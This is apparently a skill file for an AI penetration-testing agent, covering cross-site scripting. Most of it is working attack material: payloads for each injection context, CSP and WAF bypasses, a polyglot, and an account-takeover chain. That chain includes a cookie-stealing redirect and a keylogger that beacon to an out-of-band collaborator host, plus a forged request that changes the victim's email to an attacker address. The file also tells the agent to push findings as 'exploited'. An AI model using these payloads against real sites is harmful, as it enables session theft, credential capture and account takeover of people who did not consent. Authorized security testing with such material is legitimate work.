---
name: web-xss
description: Cross-Site Scripting — reflected, stored, and DOM-based; context-aware bypasses, CSP bypass, XSS-to-ATO chains, BeEF hooking. Load when user input is reflected into responses.
---
# SKILL: web-xss
SCOPE: Reflected, Stored, DOM-based XSS — context-aware bypasses, CSP bypass,
       XSS-to-ATO chains, BeEF hooking.
Load when user-controlled input is reflected or stored in HTML/JavaScript context.

---
## CONTEXT DETECTION

  Determine injection context FIRST (changes payload entirely):
    HTML body:      <h1>INJECT</h1>               → <script>alert(1)</script>
    HTML attribute: <input value="INJECT">         → "><script>alert(1)</script> or " onmouseover="alert(1)
    JS variable:    var x = "INJECT";             → ";alert(1)//  or \";alert(1)//
    JS template:    `Hello ${INJECT}`             → ${alert(1)}
    URL parameter:  href="https://x/?q=INJECT"   → javascript:alert(1) (if href)
    CSS value:      style="color: INJECT"         → red;}</style><script>alert(1)</script>

---
## PAYLOAD MATRIX BY CONTEXT

### HTML Body
  <script>alert(document.domain)</script>
  <img src=x onerror=alert(1)>
  <svg onload=alert(1)>
  <body onpageshow=alert(1)>
  <details open ontoggle=alert(1)>

### HTML Attribute (breaking out)
  " onmouseover="alert(1)
  " autofocus onfocus="alert(1)
  "><img src=x onerror=alert(1)>

### JavaScript String
  ';alert(1)//
  \';alert(1)//
  ${alert(1)}   (template literal)

### URL/href attribute
  javascript:alert(1)
  data:text/html,<script>alert(1)</script>

---
## CSP BYPASS TECHNIQUES

  Check current CSP:
    curl -sI "https://{{TARGET}}/page" | grep -i content-security-policy

  Common bypasses:
    1. JSONP endpoint on whitelisted domain: ?callback=alert(1)
    2. Angular (if ng-app whitelisted): {{constructor.constructor('alert(1)')()}}
    3. script-src 'unsafe-inline': any <script> works
    4. script-src with CDN: inject from allowed CDN (cdnjs.cloudflare.com)
    5. data: URI (if allowed): <script src="data:,alert(1)"></script>
    6. object-src not set: <object data="javascript:alert(1)">

---
## WAF BYPASS FOR XSS

  Encoding:
    %3Cscript%3Ealert(1)%3C/script%3E
    &#60;script&#62;alert(1)&#60;/script&#62;
    <ScRiPt>alert(1)</sCriPt>

  Event handler variations:
    onload, onerror, onmouseover, onfocus, onblur, onkeydown, onclick, onscroll

  Polyglots:
    jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e

---
## XSS → ATO CHAIN

  Step 1: Inject payload that steals session cookie:
    <script>document.location='http://oob.{{COLLAB}}/?c='+document.cookie</script>

  Step 2: CSRF via XSS (bypass SameSite with XSS same-origin):
    <script>
    fetch('/api/email/change',{method:'POST',credentials:'include',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({email:'attacker@evil.com'})})
    </script>

  Step 3: Keylogging / credential harvest:
    document.addEventListener('keydown', function(e){
      new Image().src='http://oob.{{COLLAB}}/?k='+e.key;
    });

---
## STORED XSS HUNTING TARGETS

  Priority injection points:
  - Profile fields (name, bio, company, address)
  - File upload filename (if rendered in file list)
  - Comment/review/feedback forms
  - Support ticket subject/body
  - Error messages that include user input
  - Admin panels that display user-submitted data
  - Log viewers that display request data

  Test stored XSS by:
  1. Submitting payload in controlled field
  2. Browsing to the page where the data is displayed
  3. Checking if payload executes

  PROVE THE POTENTIAL (mandatory to claim "exploited"):
  A payload that only APPEARS in the DOM is at most "suspected". To reach
  "confirmed"/"exploited" you must DEMONSTRATE execution, not narrate it:
  - Dispatch the `headless-browser` agent to render the payload in a real browser,
    observe execution (dialog / beacon request / window marker) and CAPTURE a
    screenshot at the moment it fires.
  - For impact, safely read `document.cookie` (prove session cookie reachable /
    not HttpOnly) or exfiltrate a CANARY value to a marker sink — never real PII.
  - Push with status "exploited", the screenshot in `screenshots`, and an objective
    note in `extracted_data` (e.g. "JS executed; cookie HttpOnly=absent"). Without
    the screenshot + observed-execution artifact the server gate downgrades to
    "confirmed". Write reports as "demonstrated", never "potentially leading to...".
  - Stored XSS firing in an ADMIN's context = the "steal another admin's session"
    step of an attack chain — push it with the chain's chain_id/chain_step.

---
## IMPACT ESCALATION

  Self-XSS (own data, no victim):       Informational — unsubmittable alone
  Reflected XSS (GET, no auth wall):     Medium
  Reflected XSS (POST, requires trick):  Low-Medium
  Stored XSS (any visitor):             High
  Stored XSS (admin panel):             High-Critical
  XSS + cookie theft → ATO:            Critical

---
## ROUTING
  ATO chain discovered → auth-session/SKILL.md
  WAF blocking        → bypass-evasion/SKILL.md
  CSRF chain possible → add CSRF note in report
  Finding confirmed   → finding-qualification/SKILL.md
